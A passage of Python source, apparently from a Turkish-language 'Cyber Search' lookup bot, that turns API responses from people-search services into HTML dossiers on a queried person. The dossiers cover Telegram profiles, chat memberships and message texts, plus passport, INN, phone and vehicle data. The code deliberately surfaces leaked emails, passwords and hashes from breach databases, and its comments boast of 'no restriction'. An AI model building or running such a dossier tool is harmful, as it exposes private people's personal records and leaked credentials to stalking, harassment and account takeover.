KGZ1bmN0aW9uKGEpe25hdmxpbmtbYS5oYXNoLnNsaWNlKDEpXT1hO30pOwp2YXIgaW5kZXg9c2VjdHMubWFwKGZ1bmN0aW9uKHNlY3Qpewp2YXIgcm93cz1bXS5zbGljZS5jYWxsKHNlY3QucXVlcnlTZWxlY3RvckFsbCgnLmNhcmQtcm93JykpOwpyZXR1cm57c2VjdDpzZWN0LGJhZGdlOnNlY3QucXVlcnlTZWxlY3RvcignLm4nKSx0b3RhbDpzZWN0LnF1ZXJ5U2VsZWN0b3IoJy5uJyk/c2VjdC5xdWVyeVNlbGVjdG9yKCcubicpLnRleHRDb250ZW50OicnLHJvd3M6cm93cyx0ZXh0OnJvd3MubWFwKGZ1bmN0aW9uKHRyKXtyZXR1cm4gdHIudGV4dENvbnRlbnQudG9Mb3dlckNhc2UoKX0pfTsKfSk7CnZhciBlbXB0eT1kb2N1bWVudC5jcmVhdGVFbGVtZW50KCdwJyk7ZW1wdHkuY2xhc3NOYW1lPSdub3JlcyBjYXBzJztlbXB0eS50ZXh0Q29udGVudD0nU29udcOnIHlvay4nOwp2YXIgbWFpbj1kb2N1bWVudC5xdWVyeVNlbGVjdG9yKCdtYWluJyk7aWYobWFpbiltYWluLmFwcGVuZENoaWxkKGVtcHR5KTsKdmFyIHRpbWVyPTA7CmZ1bmN0aW9uIHJ1bigpewp2YXIgdGVybT1xLnZhbHVlLnRyaW0oKS50b0xvd2VyQ2FzZSgpO3ZhciBhbnk9ZmFsc2U7CmluZGV4LmZvckVhY2goZnVuY3Rpb24oZW50cnkpewp2YXIgbmFycm93ZWQ9ISF0ZXJtO3ZhciBoaXRzPTA7CmZvcih2YXIgaT0wO2k8ZW50cnkucm93cy5sZW5ndGg7aSsrKXt2YXIgb2s9IXRlcm18fGVudHJ5LnRleHRbaV0uaW5kZXhPZih0ZXJtKT4tMTtlbnRyeS5yb3dzW2ldLmhpZGRlbj0hb2s7aWYob2spaGl0cysrO30KaWYoZW50cnkuYmFkZ2Upe2VudHJ5LmJhZGdlLnRleHRDb250ZW50PW5hcnJvd2VkP1N0cmluZyhoaXRzKTplbnRyeS50b3RhbDtlbnRyeS5iYWRnZS5jbGFzc05hbWU9bmFycm93ZWQmJmhpdHM/J24gaGl0Jzonbic7fQp2YXIgbGl2ZT0hbmFycm93ZWR8fGhpdHM+MDtlbnRyeS5zZWN0LmhpZGRlbj0hbGl2ZTsKdmFyIGxpbms9bmF2bGlua1tlbnRyeS5zZWN0LmlkXTsKaWYobGluayl7bGluay5oaWRkZW49IWxpdmU7aWYobGluay5sYXN0Q2hpbGQmJmxpbmsubGFzdENoaWxkLnRhZ05hbWU9PT0nQicpbGluay5sYXN0Q2hpbGQudGV4dENvbnRlbnQ9bmFycm93ZWQ/U3RyaW5nKGhpdHMpOmVudHJ5LnRvdGFsO30KaWYobmFycm93ZWQmJmxpdmUpZW50cnkuc2VjdC5vcGVuPXRydWU7aWYobGl2ZSlhbnk9dHJ1ZTsKfSk7CmVtcHR5LnN0eWxlLmRpc3BsYXk9KHRlcm0mJiFhbnkpPydibG9jayc6J25vbmUnOwp9CnEuYWRkRXZlbnRMaXN0ZW5lcignaW5wdXQnLGZ1bmN0aW9uKCl7Y2xlYXJUaW1lb3V0KHRpbWVyKTt0aW1lcj1zZXRUaW1lb3V0KHJ1biwxMTApO30pOwp9CnNlY3RzLmZvckVhY2goZnVuY3Rpb24oc2VjdCl7CnZhciBjYnRuPXNlY3QucXVlcnlTZWxlY3RvcignLmNvcHknKTtpZighY2J0bilyZXR1cm47CmNidG4uYWRkRXZlbnRMaXN0ZW5lcignY2xpY2snLGZ1bmN0aW9uKGUpewplLnByZXZlbnREZWZhdWx0KCk7ZS5zdG9wUHJvcGFnYXRpb24oKTsKdmFyIHRleHQ9c2VjdC5pbm5lclRleHQ7dmFyIGRvbmU9ZnVuY3Rpb24oKXtjYnRuLmNsYXNzTGlzdC5hZGQoJ2RvbmUnKTtzZXRUaW1lb3V0KGZ1bmN0aW9uKCl7Y2J0bi5jbGFzc0xpc3QucmVtb3ZlKCdkb25lJyl9LDEyMDApfTsKaWYobmF2aWdhdG9yLmNsaXBib2FyZCYmbmF2aWdhdG9yLmNsaXBib2FyZC53cml0ZVRleHQpbmF2aWdhdG9yLmNsaXBib2FyZC53cml0ZVRleHQodGV4dCkudGhlbihkb25lLGZ1bmN0aW9uKCl7fSk7ZWxzZSBkb25lKCk7Cn0pOwp9KTsKfSkoKTsK").decode("utf-8")
    return css, js


def _mobius_pick(d, *keys):
    if not isinstance(d, dict):
        return None
    for k in keys:
        if k in d and d[k] not in (None, "", [], {}):
            return d[k]
    low = {str(k).lower(): v for k, v in d.items()}
    for k in keys:
        v = low.get(str(k).lower())
        if v not in (None, "", [], {}):
            return v
    return None


def _mobius_normalize(resp):
    """API cevabini duzgun listelere ayir (TeleScan, Kratos, Mobius, Gifts)."""
    profile = {}
    groups = []
    messages = []
    gifts = []
    leaks = []
    names = []
    usernames = []
    sources_seen = set()

    def add_group(item, source=""):
        if not isinstance(item, dict):
            return
        title = _mobius_pick(item, "Название чата", "title", "name", "chat_title", "Чат", "chat")
        uname = _mobius_pick(item, "Ссылка / Юзернейм", "username", "usernames", "link", "chat_username")
        if isinstance(uname, list) and uname:
            uname = uname[0]
        if uname:
            uname = str(uname).lstrip("@")
        msgs = _mobius_pick(item, "Сообщений пользователя", "messages_count", "messages", "count", "msg_count")
        first = _mobius_pick(item, "Первое сообщение в чате", "first_message", "first_seen", "first")
        last = _mobius_pick(item, "Последнее сообщение в чате", "last_message", "last_seen", "last", "record_date")
        how = _mobius_pick(item, "how", "how_we_know", "source_type", "relation")
        if not title and not uname:
            return
        groups.append({
            "title": str(title or uname or "—"),
            "username": str(uname or ""),
            "messages": str(msgs) if msgs is not None else "",
            "first": str(first or ""),
            "last": str(last or ""),
            "how": str(how or "üye, yazdı"),
            "source": source,
        })

    def add_message(item, source=""):
        if not isinstance(item, dict):
            return
        text = _mobius_pick(item, "Текст сообщения", "text", "message", "msg", "content", "body")
        if text is None:
            return
        date = _mobius_pick(item, "Дата и время", "date", "time", "datetime", "created_at", "ts")
        chat = _mobius_pick(item, "Чат", "chat", "chat_title", "title", "group")
        cun = _mobius_pick(item, "chat_username", "username", "Ссылка / Юзернейм")
        if isinstance(cun, list) and cun:
            cun = cun[0]
        if cun:
            cun = str(cun).lstrip("@")
        # avoid treating profile username as chat username when no chat
        if cun and not chat and _mobius_pick(item, "user_id", "Telegram ID"):
            cun = ""
        messages.append({
            "text": str(text),
            "date": str(date or ""),
            "chat": str(chat or ""),
            "chat_username": str(cun or ""),
            "source": source,
        })

    def add_gift(item, source=""):
        if not isinstance(item, dict):
            return
        title = _mobius_pick(item, "Подарок", "NFT Подарок", "gift", "name", "title", "gift_name")
        sender = _mobius_pick(item, "Отправитель", "from", "sender", "from_user")
        model = _mobius_pick(item, "Модель", "model")
        value = _mobius_pick(item, "Оценка", "value", "price", "stars")
        recv = _mobius_pick(item, "gift_received", "received")
        sent = _mobius_pick(item, "gift_sent", "sent")
        cnt = _mobius_pick(item, "Всего подарков", "gifts_count", "gift_received_cnt")
        if not any([title, sender, model, value, recv, sent, cnt]):
            return
        gifts.append({
            "title": str(title or recv or (f"Toplam: {cnt}" if cnt else "Hediye")),
            "from": str(sender or ""),
            "model": str(model or sent or ""),
            "value": str(value or ""),
            "source": source,
        })

    def add_leak(item, source=""):
        if not isinstance(item, dict):
            return
        email = _mobius_pick(item, "Email", "email", "mail")
        pwd = _mobius_pick(item, "Password", "password", "pass", "hash")
        phone = _mobius_pick(item, "Phone", "phone", "telefon")
        nick = _mobius_pick(item, "NickName", "username", "login", "nick")
        name = _mobius_pick(item, "FullName", "name", "Имя")
        ip = _mobius_pick(item, "IP", "ip")
        link = _mobius_pick(item, "Link", "link", "url")
        db = _mobius_pick(item, "database", "db", "source", "breach") or source
        if not any([email, pwd, phone]) and not (db and (pwd or email)):
            if not (db and nick and not _mobius_pick(item, "user_id", "Telegram ID")):
                return
        extra = {}
        skip = {
            "email", "password", "phone", "nickname", "username", "fullname", "name", "ip", "link",
            "database", "db", "source", "breach", "mail", "pass", "hash", "login", "nick", "telefon",
            "first_name", "имя",
        }
        for k, v in item.items():
            if str(k).lower() in skip or v in (None, "", [], {}) or isinstance(v, (dict, list)):
                continue
            extra[str(k)] = v
        leaks.append({
            "database": str(db or "—"),
            "email": str(email or ""),
            "password": str(pwd or ""),
            "phone": str(phone or ""),
            "nick": str(nick or ""),
            "name": str(name or ""),
            "ip": str(ip or ""),
            "link": str(link or ""),
            "extra": extra,
            "source": source,
        })

    def merge_profile(item, source=""):
        if not isinstance(item, dict):
            return
        mapping = [
            ("user_id", ("user_id", "Telegram ID", "tg_id", "id", "TelegramID")),
            ("username", ("username", "Username", "Юзернейм")),
            ("first_name", ("first_name", "name", "Имя", "FullName")),
            ("last_name", ("last_name",)),
            ("bio", ("bio", "О себе", "about")),
            ("phone", ("phone", "Phone")),
            ("chats_count", ("Найдено чатов", "chats_count")),
            ("messages_count", ("Сообщений в чатах", "messages_count")),
            ("first_message", ("Первое сообщение", "first_message")),
            ("last_message", ("Последнее сообщение", "last_message")),
            ("gifts_count", ("gifts_count", "Всего подарков", "gift_received_cnt")),
        ]
        for dst, keys in mapping:
            if not profile.get(dst):
                v = _mobius_pick(item, *keys)
                if v is not None:
                    profile[dst] = v
        hu = _mobius_pick(item, "usernames_history", "История юзернеймов", "usernames")
        hn = _mobius_pick(item, "first_names_history", "История имён", "names", "name_history")
        if hu:
            if isinstance(hu, list):
                for x in hu:
                    if isinstance(x, dict):
                        usernames.append(str(_mobius_pick(x, "username", "value") or x))
                    else:
                        usernames.append(str(x).lstrip("@"))
            else:
                for p in re.split(r"[,;|\n]+", str(hu)):
                    p = p.strip().lstrip("@")
                    if p:
                        usernames.append(p)
        if hn:
            if isinstance(hn, list):
                for x in hn:
                    if isinstance(x, dict):
                        names.append(str(_mobius_pick(x, "first_name", "name", "value") or x))
                    else:
                        names.append(str(x))
            else:
                for p in re.split(r"[,;|\n]+", str(hn)):
                    p = p.strip()
                    if p:
                        names.append(p)

    def walk(obj, source="", depth=0):
        if depth > 14:
            return
        if isinstance(obj, list):
            for it in obj:
                walk(it, source, depth + 1)
            return
        if not isinstance(obj, dict):
            return
        if "result" in obj and isinstance(obj["result"], (dict, list)):
            walk(obj["result"], source or str(obj.get("source") or obj.get("service") or ""), depth + 1)
            return
        if "_body" in obj:
            walk(obj["_body"], source, depth + 1)
            return
        if "data" in obj and isinstance(obj["data"], (dict, list)):
            data = obj["data"]
            if isinstance(data, dict) and isinstance(data.get("results"), dict):
                for sk, sv in data["results"].items():
                    walk(sv, source or str(sk), depth + 1)
                return
            walk(data, source, depth + 1)
            return

        for key, handler in (
            ("chats", "group"), ("groups", "group"), ("chat_list", "group"),
            ("messages", "message"), ("msgs", "message"),
            ("gifts", "gift"), ("nft", "gift"),
            ("records", "auto"), ("items", "auto"), ("results", "auto"),
        ):
            if key in obj and isinstance(obj[key], list):
                for it in obj[key]:
                    if handler == "group":
                        add_group(it, source)
                    elif handler == "message":
                        add_message(it, source)
                    elif handler == "gift":
                        add_gift(it, source)
                    else:
                        walk(it, source, depth + 1)

        if any(k in obj for k in ("user_id", "Telegram ID", "tg_id", "first_name", "Имя", "bio", "О себе")):
            if not any(k in obj for k in ("Текст сообщения", "text", "Название чата")):
                merge_profile(obj, source)

        if any(k in obj for k in ("Название чата", "chat_title")) or (
            _mobius_pick(obj, "title") and _mobius_pick(obj, "messages_count", "Сообщений пользователя")
        ):
            if "Текст сообщения" not in obj and "text" not in obj:
                add_group(obj, source)

        if any(k in obj for k in ("Текст сообщения", "message", "msg")) or (
            "text" in obj and any(k in obj for k in ("date", "Дата и время", "chat", "Чат"))
        ):
            add_message(obj, source)

        if any(k in obj for k in ("Подарок", "NFT Подарок", "gift_received", "gift_sent")):
            add_gift(obj, source)

        if any(k in obj for k in ("Email", "email", "Password", "password")) and not any(
            k in obj for k in ("user_id", "Telegram ID", "Текст сообщения")
        ):
            add_leak(obj, source)

        for k, v in obj.items():
            if k in ("chats", "groups", "messages", "gifts", "records", "items", "results", "data", "result", "_body"):
                continue
            if isinstance(v, (dict, list)):
                walk(v, source, depth + 1)

    results = resp.get("results") if isinstance(resp, dict) else None
    if isinstance(results, dict):
        for source_key, sdata in results.items():
            title = source_key
            if isinstance(sdata, dict):
                title = sdata.get("source") or sdata.get("service") or source_key
            sources_seen.add(str(title))
            walk(sdata, str(title))
    elif isinstance(results, list):
        walk(results, "results")

    groups_data = resp.get("groups") if isinstance(resp, dict) else None
    if isinstance(groups_data, dict):
        for gname, gdata in groups_data.items():
            sources_seen.add(str(gname))
            walk(gdata, str(gname))

    walk(resp, "")

    seen_g, uniq_g = set(), []
    for g in groups:
        key = (g["title"].lower(), g["username"].lower())
        if key in seen_g:
            continue
        seen_g.add(key)
        uniq_g.append(g)
    groups = uniq_g

    seen_m, uniq_m = set(), []
    for m in messages:
        key = (m["text"][:100], m["date"], m["chat"])
        if key in seen_m:
            continue
        seen_m.add(key)
        uniq_m.append(m)
    messages = uniq_m

    names = list(dict.fromkeys([n for n in names if n]))
    usernames = list(dict.fromkeys([u.lstrip("@") for u in usernames if u]))

    return {
        "profile": profile,
        "groups": groups,
        "messages": messages,
        "gifts": gifts,
        "leaks": leaks,
        "names": names,
        "usernames": usernames,
        "sources": sorted(sources_seen),
    }

def mobius_build_html_report(resp, aranan, search_type=None):
    """14 servis → 14 HTML şablon. Telegram ayrı; diğerleri servise özel + tam veri."""
    st = (search_type or "auto").lower().strip()
    if st in ("tg", "telegram"):
        return _mobius_html_telegram(resp, aranan, search_type)
    # Servise özel şablonlar (hepsi kısıtlamasız tam veri içerir)
    builders = {
        "fio": _mobius_html_svc_fio,
        "phone": _mobius_html_svc_phone,
        "email": _mobius_html_svc_email,
        "vk": _mobius_html_svc_vk,
        "passport": _mobius_html_svc_passport,
        "inn": _mobius_html_svc_inn,
        "social": _mobius_html_svc_social,
        "docs": _mobius_html_svc_docs,
        "net": _mobius_html_svc_net,
        "realty": _mobius_html_svc_realty,
        "company": _mobius_html_svc_company,
        "auto": _mobius_html_svc_auto,
        "vehicle": _mobius_html_svc_auto,
    }
    fn = builders.get(st, _mobius_html_svc_auto)
    return fn(resp, aranan, search_type)


def _mobius_collect_flat(resp):
    """API'deki TÜM kayıtlar — kısıtlama yok."""
    out = []

    def add(src, item):
        if item is None:
            return
        out.append((str(src), item))

    if not isinstance(resp, dict):
        add("raw", resp)
        return out

    groups = resp.get("groups")
    if isinstance(groups, dict) and groups:
        for gname, gdata in groups.items():
            if isinstance(gdata, dict):
                recs = gdata.get("records")
                if isinstance(recs, list) and recs:
                    for r in recs:
                        add(gname, r)
                else:
                    add(gname, gdata)
            else:
                add(gname, gdata)
        if out:
            return out

    results = resp.get("results")
    if isinstance(results, dict):
        for source, sdata in results.items():
            if not isinstance(sdata, dict):
                add(source, sdata)
                continue
            inner = sdata.get("result")
            if not isinstance(inner, dict):
                add(source, sdata)
                continue
            data = inner.get("data")
            if not isinstance(data, dict):
                add(source, inner)
                continue
            ir = data.get("results")
            if isinstance(ir, dict):
                for key, items in ir.items():
                    src = f"{source} · {key}" if key else source
                    if isinstance(items, list):
                        for it in items:
                            add(src, it)
                    elif items is not None:
                        add(src, items)
            elif isinstance(ir, list):
                for it in ir:
                    add(source, it)
            else:
                extra = {
                    k: v for k, v in data.items()
                    if k not in ("results", "results_count", "services_found", "count")
                }
                add(source, extra if extra else inner)
        if out:
            return out

    for k, v in resp.items():
        if k in ("query", "kind", "results_count", "elapsed_seconds", "search_id",
                 "report_url", "services_used", "results", "groups"):
            continue
        add(k, v)
    return out


def _mobius_classify_html(src, rec):
    s = (src or "").lower()
    if not isinstance(rec, dict):
        return "Diğer"
    keys = {str(k).lower() for k in rec.keys()}
    db = str(rec.get("database") or rec.get("db") or rec.get("source") or "").lower()
    blob = s + " " + db
    if any(x in blob for x in ("gift", "подар", "hediye", "telegram-gifts")) and "password" not in keys:
        return "Hediyeler"
    if any(x in db for x in ("sohbet mesaj", "сообщения", "messages in chat")):
        return "Mesajlar"
    if any(x in keys for x in ("text", "message", "mesaj metni", "текст сообщения")) and any(
        x in keys for x in ("timestamp", "date", "tarih", "chat", "title")
    ):
        return "Mesajlar"
    if any(x in db for x in ("sohbetler", "чаты", "chats and")):
        return "Sohbetler"
    if any(x in keys for x in ("chat_title", "sohbet adı", "chat_id", "название чата")):
        return "Sohbetler"
    leak_w = (
        "canva", "twitter", "facebook", "rockyou", "steam", "breach", "утеч",
        "collection", "deezer", "myspace", "imesh", "moonmc", "leak", "password",
        "nvi", "peopledata", "wattpad", "linkedin",
    )
    if any(x in blob for x in leak_w) or any("password" in k for k in keys):
        return "Sızıntılar"
    if "database" in keys and any(x in keys for x in ("email", "hash", "password")):
        return "Sızıntılar"
    if any(x in blob for x in ("profile", "profil", "activity", "aktivite")):
        return "Profil"
    if any(x in keys for x in ("username", "first_name", "user_id", "telegram_id", "bio", "full_name", "name")):
        return "Profil"
    return "Diğer"



_MOBIUS_RU_SCRUB = [
    ("профиль и активность", "Profil ve aktivite"),
    ("чаты и группы", "Sohbetler ve gruplar"),
    ("сообщения в чатах", "Sohbet mesajları"),
    ("полное имя", "Tam ad"),
    ("дата рождения", "doğum tarihi"),
    ("место жительства", "ikamet yeri"),
    ("юридическое лицо", "tüzel kişi"),
    ("индивидуальный предприниматель", "bireysel girişimci"),
    ("прекратила деятельность", "faaliyeti sona erdi"),
    ("действующая", "aktif"),
    ("найдено чатов", "bulunan sohbet"),
    ("сообщений в чатах", "sohbet mesajı"),
    ("первое сообщение", "ilk mesaj"),
    ("последнее сообщение", "son mesaj"),
    ("текст сообщения", "mesaj metni"),
    ("название чата", "sohbet adı"),
    ("турция", "Türkiye"),
    ("москва", "Moskova"),
    ("чатов", "sohbet"),
    ("сообщений", "mesaj"),
    ("шт.", "adet"),
    ("имя", "ad"),
    ("фамилия", "soyad"),
    ("телефон", "telefon"),
    ("почта", "e-posta"),
    ("город", "şehir"),
    ("страна", "ülke"),
    ("адрес", "adres"),
    ("пароль", "şifre"),
    ("база", "veritabanı"),
]

def _mobius_scrub_ru(s):
    if not isinstance(s, str) or not s:
        return s
    out = s
    for a, b in _MOBIUS_RU_SCRUB:
        if a in out.lower() or a in out:
            # case-insensitive replace
            import re as _re
            out = _re.sub(_re.escape(a), b, out, flags=_re.I)
    return out

_MOBIUS_FIELD_TR = {
    "phone": "Telefon", "email": "E-posta", "username": "Kullanıcı adı",
    "first_name": "Ad", "last_name": "Soyad", "full_name": "Tam ad", "name": "Ad",
    "user_id": "Kullanıcı ID", "telegram_id": "Telegram ID", "id": "ID",
    "database": "Veritabanı", "password": "Şifre", "hash": "Hash",
    "ip": "IP", "address": "Adres", "city": "Şehir", "country": "Ülke",
    "region": "Bölge", "birth_date": "Doğum tarihi", "birthday": "Doğum günü",
    "gender": "Cinsiyet", "bio": "Biyografi", "url": "Bağlantı", "link": "Bağlantı",
    "inn": "INN", "snils": "SNILS", "passport": "Pasaport", "ogrn": "OGRN",
    "company": "Şirket", "organization": "Kuruluş", "title": "Başlık",
    "text": "Metin", "message": "Mesaj", "timestamp": "Tarih", "date": "Tarih",
    "reg_date": "Kayıt", "created": "Oluşturulma", "updated": "Güncelleme",
    "followers": "Takipçiler", "vk_id": "VK ID", "facebook_id": "Facebook ID",
    "steam_id": "Steam ID", "uid": "UID", "dob": "Doğum tarihi",
    "father_name": "Baba adı", "mother_name": "Anne adı", "district": "İlçe",
    "plate": "Plaka", "vin": "VIN", "brand": "Marka", "model": "Model",
    "domain": "Alan adı", "carrier": "Operatör", "operator": "Operatör",
    "имя": "Ad", "фамилия": "Soyad", "телефон": "Telefon", "почта": "E-posta",
    "адрес": "Adres", "город": "Şehir", "страна": "Ülke", "база": "Veritabanı",
    "пароль": "Şifre", "данные": "Veri",
}


def _mobius_tr_key(k):
    key = str(k).lower().strip()
    if key in _MOBIUS_FIELD_TR:
        return _MOBIUS_FIELD_TR[key]
    return _mobius_scrub_ru(str(k))


def _mobius_render_value(v):
    """Değer HTML — metin KESİLMEZ."""
    if v is None:
        return ""
    if isinstance(v, bool):
        return "Evet" if v else "Hayır"
    if isinstance(v, (int, float)):
        return html.escape(str(v))
    if isinstance(v, str):
        return html.escape(_mobius_scrub_ru(v))
    if isinstance(v, list):
        if not v:
            return "<span class='muted'>(boş)</span>"
        if all(not isinstance(x, (dict, list)) for x in v):
            return html.escape(", ".join(str(x) for x in v))
        parts = []
        for i, item in enumerate(v, 1):
            parts.append(
                "<div class='sub'><span class='src-tag'>#" + str(i) + "</span>"
                + _mobius_render_value(item) + "</div>"
            )
        return "".join(parts)
    if isinstance(v, dict):
        rows = []
        for k, val in v.items():
            if val is None or val == "":
                continue
            if isinstance(val, (list, dict)) and not val:
                continue
            label = html.escape(_mobius_tr_key(k))
            if isinstance(val, (dict, list)):
                rows.append(
                    "<div class='kv'><span class='k'>" + label + "</span>"
                    "<div class='vv'>" + _mobius_render_value(val) + "</div></div>"
                )
            else:
                rows.append(
                    "<div class='kv'><span class='k'>" + label + "</span>"
                    "<span class='vv'>" + html.escape(str(val)) + "</span></div>"
                )
        return "".join(rows)
    return html.escape(str(v))


def _mobius_raw_parts(resp):
    parts = []
    for title, payload in _mobius_extract_all(resp):
        try:
            dump = json.dumps(payload, ensure_ascii=False, indent=2, default=str)
        except Exception:
            dump = str(payload)
        parts.append(
            "<details class='raw'><summary>" + html.escape(str(title)) + "</summary>"
            "<pre style='white-space:pre-wrap;word-break:break-word;font-size:12px;"
            "max-height:none;overflow:auto;margin:0;padding:12px;border-top:1px solid var(--line)'>"
            + html.escape(dump) + "</pre></details>"
        )
    return parts


def _mobius_html_shell(title_svc, aranan, tip, kind, elapsed, count, records, buckets, raw_parts, accent_label, focus_html=""):
    """Ortak kabuk — her servis kendi accent + focus ile çağırır."""
    CSS, JS = _mobius_css_js()
    now = datetime.now().strftime("%d.%m.%Y %H:%M")
    order = ["Profil", "Sohbetler", "Mesajlar", "Hediyeler", "Sızıntılar", "Diğer"]

    def esc(x):
        return html.escape(str(x) if x is not None else "")

    def card(src, rec, idx):
        body = _mobius_render_value(rec) if isinstance(rec, (dict, list)) else esc(rec)
        return (
            "<div class='card-row'>"
            "<div class='src-tag'>#" + str(idx) + " · " + esc(src) + "</div>"
            + body + "</div>"
        )

    def sect(sid, title, items):
        if not items:
            return ""
        body = "".join(card(src, rec, i) for i, (src, rec) in enumerate(items, 1))
        return (
            "<details class='sect' id='" + sid + "' open>"
            "<summary class='head'><i class='chev'></i> " + esc(title)
            + " <span class='n'>" + str(len(items)) + "</span></summary>"
            "<div class='fold'><div class='card-list'>" + body + "</div></div></details>"
        )

    sections = "".join(sect(k.lower(), k, buckets.get(k) or []) for k in order)
    sections += (
        "<details class='sect' id='raw'>"
        "<summary class='head'><i class='chev'></i> Ham API kaynakları"
        " <span class='n'>" + str(len(raw_parts)) + "</span></summary>"
        "<div class='fold'>" + "".join(raw_parts) + "</div></details>"
    )

    toc = []
    for k in order:
        if buckets.get(k):
            toc.append(
                "<a href='#" + k.lower() + "'><span>" + k + "</span><b>"
                + str(len(buckets[k])) + "</b></a>"
            )
    toc.append("<a href='#raw'><span>Ham API</span><b>" + str(len(raw_parts)) + "</b></a>")

    tiles = "".join(
        "<div class='tile'><span class='n'>" + str(len(buckets[k])) + "</span>"
        "<span class='l caps'>" + k + "</span></div>"
        for k in order if buckets.get(k)
    )

    facts = (
        "<div class='fact'><span class='l caps'>Sorgu</span><span class='v'>" + esc(aranan) + "</span></div>"
        "<div class='fact'><span class='l caps'>Servis</span><span class='v'>" + esc(tip) + "</span></div>"
        "<div class='fact'><span class='l caps'>Şablon</span><span class='v'>" + esc(accent_label) + "</span></div>"
        "<div class='fact'><span class='l caps'>API tür</span><span class='v'>" + esc(kind) + "</span></div>"
        + (("<div class='fact'><span class='l caps'>Süre</span><span class='v'>" + esc(elapsed) + " sn</span></div>") if elapsed is not None else "")
        + (("<div class='fact'><span class='l caps'>API kayıt</span><span class='v'>" + esc(count) + "</span></div>") if count is not None else "")
        + "<div class='fact'><span class='l caps'>Listelenen</span><span class='v'>" + str(len(records)) + "</span></div>"
    )

    extra_css = (
        ".kv{display:grid;grid-template-columns:1fr;gap:2px;padding:10px 0;"
        "border-bottom:1px solid var(--line)}"
        "@media (min-width:720px){.kv{grid-template-columns:minmax(140px,220px) 1fr;gap:4px 16px}}"
        ".kv .k{color:var(--fg-2);font-size:12px;font-weight:500;letter-spacing:.04em;"
        "text-transform:uppercase}"
        ".kv .vv{color:var(--fg);font-size:15px;overflow-wrap:anywhere;white-space:pre-wrap;line-height:1.45}"
        ".sub{margin:8px 0 8px 4px;padding:8px 0 8px 12px;border-left:2px solid var(--line)}"
        ".card-row{padding:16px 0;border-bottom:1px solid var(--line)}"
        ".card-row .kv:last-child{border-bottom:none}"
        ".src-tag{display:inline-block;font-size:11px;padding:3px 10px;margin-bottom:10px;"
        "border:1px solid var(--line);color:var(--fg-2);border-radius:4px}"
        ".svc-badge{display:inline-block;margin-top:10px;padding:6px 12px;border:1px solid var(--line);"
        "font-size:12px;letter-spacing:.08em;text-transform:uppercase;color:var(--fg-2)}"
        ".focus-box{margin-top:24px;padding:16px;border:1px solid var(--line);border-radius:8px}"
        ".focus-box h2{margin:0 0 12px;font-size:12px;letter-spacing:.08em;text-transform:uppercase;color:var(--fg-2)}"
        "h1{font-size:clamp(24px,6vw,40px)!important}"
        ".tiles{grid-template-columns:repeat(2,minmax(0,1fr))!important;gap:20px!important}"
        "@media (min-width:720px){.tiles{grid-template-columns:repeat(auto-fit,minmax(160px,1fr))!important}}"
        ".raw summary{font-size:13px}"
        "pre{font-size:11px!important}"
    )

    return (
        "<!doctype html><html lang='tr'><head>"
        "<meta charset='utf-8'>"
        "<meta name='viewport' content='width=device-width, initial-scale=1'>"
        "<title>Cyber Search — " + esc(title_svc) + " — " + esc(aranan) + "</title>"
        "<style>" + CSS + extra_css + "</style></head><body>"
        "<header class='top'><div class='wrap'>"
        "<span class='brand'><span class='word'>Cyber Search</span></span>"
        "<input class='find' id='q' type='search' placeholder='Raporda ara' autocomplete='off' spellcheck='false'>"
        "<button class='theme' id='theme' type='button'>Tema</button>"
        "</div></header>"
        "<div class='wrap page'>"
        "<p class='caps kicker'>" + esc(title_svc) + " · " + esc(now) + "</p>"
        "<section class='hero'>"
        "<div class='who'><div class='names'><h1>" + esc(aranan) + "</h1>"
        "<div class='svc-badge'>" + esc(accent_label) + "</div></div></div>"
        + (focus_html or "")
        + "<div class='tiles'>" + tiles + "</div>"
        + "<div class='facts'>" + facts + "</div>"
        + "</section>"
        + "<nav class='index'><div class='strip'>" + "".join(toc) + "</div></nav>"
        + "<main>" + sections + "</main>"
        + "<p class='caps' style='margin-top:40px;text-align:center'>Cyber Search · "
        + esc(title_svc) + " · @dijitaliz · kısıtlama yok</p>"
        + "</div><script>" + JS + "</script></body></html>"
    )


def _mobius_svc_base(resp, aranan, search_type, title_svc, accent_label, focus_keys=None):
    """Servis şablonları için ortak hazırlık + isteğe bağlı öne çıkan alanlar."""
    if not isinstance(resp, dict):
        resp = {"raw": str(resp)}
    tip = _MOBIUS_TYPE_LABEL.get(search_type, search_type or title_svc)
    elapsed = resp.get("elapsed_seconds")
    count = resp.get("results_count")
    kind = resp.get("kind") or resp.get("type") or "—"
    records = _mobius_collect_flat(resp)
    order = ["Profil", "Sohbetler", "Mesajlar", "Hediyeler", "Sızıntılar", "Diğer"]
    buckets = {k: [] for k in order}
    for src, rec in records:
        buckets[_mobius_classify_html(src, rec)].append((src, rec))
    raw_parts = _mobius_raw_parts(resp)

    focus_html = ""
    if focus_keys:
        hits = []
        for src, rec in records:
            if not isinstance(rec, dict):
                continue
            found = {}
            for k, v in rec.items():
                kl = str(k).lower()
                if any(fk in kl for fk in focus_keys) and v not in (None, ""):
                    found[k] = v
            if found:
                hits.append((src, found))
        if hits:
            body = ""
            for i, (src, found) in enumerate(hits, 1):  # tümü — kısıt yok
                body += (
                    "<div class='card-row'><div class='src-tag'>#" + str(i) + " · "
                    + html.escape(str(src)) + "</div>"
                    + _mobius_render_value(found) + "</div>"
                )
            focus_html = (
                "<div class='focus-box'><h2>Bu servise özel öne çıkan alanlar ("
                + str(len(hits)) + ")</h2><div class='card-list'>" + body + "</div></div>"
            )

    return _mobius_html_shell(
        title_svc, aranan, tip, kind, elapsed, count, records, buckets, raw_parts,
        accent_label, focus_html,
    )


def _mobius_html_svc_fio(resp, aranan, search_type=None):
    return _mobius_svc_base(
        resp, aranan, search_type or "fio",
        "Kişisel Bilgiler", "🕵️ Kişisel Bilgiler HTML",
        focus_keys=("name", "имя", "fio", "full_name", "birth", "dob", "gender", "пол", "passport", "tc"),
    )


def _mobius_html_svc_phone(resp, aranan, search_type=None):
    return _mobius_svc_base(
        resp, aranan, search_type or "phone",
        "Telefon", "📲 Telefon HTML",
        focus_keys=("phone", "telefon", "operator", "carrier", "номер"),
    )


def _mobius_html_svc_email(resp, aranan, search_type=None):
    return _mobius_svc_base(
        resp, aranan, search_type or "email",
        "E-posta", "📧 E-posta HTML",
        focus_keys=("email", "mail", "почта", "password", "hash"),
    )


def _mobius_html_svc_vk(resp, aranan, search_type=None):
    return _mobius_svc_base(
        resp, aranan, search_type or "vk",
        "VKontakte", "💬 VKontakte HTML",
        focus_keys=("vk", "vkontakte", "vk_id", "vkid", "city", "город"),
    )


def _mobius_html_svc_passport(resp, aranan, search_type=None):
    return _mobius_svc_base(
        resp, aranan, search_type or "passport",
        "Pasaport", "📄 Pasaport HTML",
